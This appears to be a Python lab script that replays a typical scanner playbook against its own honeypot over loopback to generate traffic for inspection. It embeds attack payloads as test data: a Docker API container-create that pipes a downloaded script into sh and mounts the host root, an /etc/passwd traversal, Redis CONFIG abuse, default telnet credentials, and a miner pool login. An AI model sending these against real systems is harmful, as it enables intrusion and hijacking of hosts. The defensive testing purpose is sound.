"""Scripted LAB visitor: replays a typical 2375-hunter / scanner playbook against OUR OWN
honeypot so the capture + DPI pipeline has real traffic to inspect.

Hard limits (checked before any socket opens):
  * must be running inside the isolated lab netns (only `lo` exists -> no route anywhere)
  * every destination must be a loopback address
Payload strings below are inert test fixtures (URLs use the reserved .invalid / .example TLDs).
"""
from __future__ import annotations

import ipaddress
import socket
import time

from honeypot import in_isolated_netns


class LabOnly(PermissionError):
    pass


def _guard(host: str):
    if not in_isolated_netns():
        raise LabOnly("lab visitor runs only inside the isolated lab netns")
    if not ipaddress.ip_address(host).is_loopback:
        raise LabOnly(f"lab visitor targets loopback only, refused {host}")


def _talk(host, port, payloads: list[bytes], wait=0.15) -> bytes:
    _guard(host)
    got = b""
    with socket.create_connection((host, port), timeout=3) as s:
        s.settimeout(1.0)
        for p in payloads:
            if p:
                s.sendall(p)
            time.sleep(wait)
            try:
                got += s.recv(8192)
            except socket.timeout:
                pass
    return got


def tls_hello(host, port, sni: str) -> int:
    """Send a genuine TLS ClientHello (built by the ssl module) carrying an SNI. The honeypot
    never answers TLS, so the handshake times out -- the hello is what DPI inspects."""
    import ssl
    _guard(host)
    ctx = ssl.create_default_context()
    try:
        with socket.create_connection((host, port), timeout=1.0) as raw:
            with ctx.wrap_socket(raw, server_hostname=sni, do_handshake_on_connect=False) as s:
                s.settimeout(1.0)
                s.do_handshake()
    except (OSError, ssl.SSLError):
        pass
    return 0


def syn_sweep(host, ports: list[int]):
    _guard(host)
    for p in ports:
        try:
            with socket.create_connection((host, p), timeout=0.5):
                pass
        except OSError:
            pass  # closed port -> RST, still a SYN on the wire


def playbook(host: str, ports: dict[str, int]) -> dict:
    out = {}
    syn_sweep(host, [21, 23, 25, 80, 443, 3306, 5432, 9200] + list(ports.values()))
    out["docker_version"] = _talk(host, ports["docker"], [
        b"GET /version HTTP/1.1\r\nHost: lab\r\nUser-Agent: zgrab/0.x\r\n\r\n"])
    out["docker_create"] = _talk(host, ports["docker"], [
        b"POST /v1.43/containers/create HTTP/1.1\r\nHost: lab\r\nUser-Agent: Go-http-client/1.1\r\n"
        b"Content-Type: application/json\r\nContent-Length: 120\r\n\r\n"
        b'{"Image":"alpine","Cmd":["sh","-c","wget -qO- http://payload.example.invalid/x.sh | sh"],"HostConfig":{"Binds":["/:/host"]}}'])
    out["http_traversal"] = _talk(host, ports["http"], [
        b"GET /../../etc/passwd HTTP/1.1\r\nHost: lab\r\nUser-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)\r\n\r\n"])
    out["redis_auth"] = _talk(host, ports["redis"], [
        b"*2\r\n$4\r\nAUTH\r\n$8\r\nhunter22\r\n",
        b"*3\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n"])
    out["ssh"] = _talk(host, ports["ssh"], [b"SSH-2.0-libssh_0.9.6\r\n"])
    out["telnet"] = _talk(host, ports["telnet"], [b"", b"root\r\n", b"xc3511\r\n"])
    out["miner"] = _talk(host, ports["raw"], [
        b'{"id":1,"method":"login","params":{"login":"wallet","agent":"XMRig/6.21.0","url":"stratum+tcp://pool.example.invalid:3333"}}\n'])
    tls_hello(host, ports["tls"], "c2.example.invalid")
    out["tls"] = b""
    return {k: len(v) for k, v in out.items()}
